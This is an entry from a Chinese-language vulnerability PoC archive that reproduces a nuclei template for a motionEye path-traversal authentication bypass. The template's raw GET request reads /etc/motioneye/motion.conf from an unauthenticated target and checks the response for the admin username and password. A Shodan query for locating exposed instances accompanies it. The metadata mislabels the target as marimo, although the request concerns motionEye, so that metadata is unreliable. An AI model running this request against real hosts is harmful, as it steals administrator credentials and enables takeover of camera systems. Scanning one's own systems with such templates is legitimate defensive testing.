---
title: 'marimo-unauth: motionEye Partial - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: marimo-team
product: marimo
published: '2026-07-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/marimo-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/hYpgmXIHGCNOBcIcmy43pyi9Lh5d7q22EC3dxZX1rvZf5Wg25UP9As6SY8mEULAf2ahtVT82-1rWHqP9rYk3jo8YOAeywIVnSM8m9A
references:
- https://github.com/advisories/GHSA-phv5-334h-mxcw
- https://pentest-tools.com/vulnerabilities-exploits/motioneye-partial-authentication-bypass_29420
- https://advisories.gitlab.com/pypi/motioneye/GHSA-phv5-334h-mxcw/
- https://meterian.io/vulns?id=ab902af0-0c60-3b24-94d8-c6c17f098161&date=2026/06/24
- https://projectdiscovery.io/nuclei
- https://my-blog-tau-ruby.vercel.app/blog/nuclei-poc-2026-06-26
- https://advisory.eventussecurity.com/advisory/motioneye-vulnerability-allows-authentication-bypass/
---

# marimo-unauth: motionEye Partial - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hYpgmXIHGCNOBcIcmy43pyi9Lh5d7q22EC3dxZX1rvZf5Wg25UP9As6SY8mEULAf2ahtVT82-1rWHqP9rYk3jo8YOAeywIVnSM8m9A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：marimo
- **收录日期**：2026-07-09
- **PoC 状态**：Public

## 描述

A path traversal vulnerability allows unauthenticated attackers to access protected resources and bypass authentication controls.

## PoC

```yaml
id: marimo-unauth

info:
  name: motionEye Partial - Authentication Bypass
  author: pussycat0x
  severity: critical
  description: |
    A path traversal vulnerability allows unauthenticated attackers to access protected resources and bypass authentication controls.
  impact:
    Attackers can steal administrator credentials without logging in, potentially leading to full administrative account compromise.
  reference:
    - https://github.com/advisories/GHSA-phv5-334h-mxcw
  metadata:
    max-request: 2
    shodan-query: http.title:"motionEye"
  tags: marimo,unauth,misconfig


http:
  - raw:
      - |
        GET /movie/1/playback//etc/motioneye/motion.conf HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

    matchers:
      - type: dsl
        dsl:
          - "status_code == 200"
          - "contains_all(body, 'admin_username','admin_password')"
        condition: and
# digest: 4a0a004730450220369d151e2bd440607a6b043f9728341aa54c664663b7f2fc21de6d9bf831ac44022100bce90dd98b98be18529e96ea52917dd348bc140bdfc59dd519f67d1dcbf4c747:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_marimo-unauth-motioneye-partial-authentication-bypass.yaml`](../../pocs/2026/2026_marimo-unauth-motioneye-partial-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/marimo-auth-bypass.yaml
- https://github.com/advisories/GHSA-phv5-334h-mxcw
- https://pentest-tools.com/vulnerabilities-exploits/motioneye-partial-authentication-bypass_29420
- https://advisories.gitlab.com/pypi/motioneye/GHSA-phv5-334h-mxcw/
- https://meterian.io/vulns?id=ab902af0-0c60-3b24-94d8-c6c17f098161&date=2026/06/24
- https://projectdiscovery.io/nuclei
- https://my-blog-tau-ruby.vercel.app/blog/nuclei-poc-2026-06-26
- https://advisory.eventussecurity.com/advisory/motioneye-vulnerability-allows-authentication-bypass/
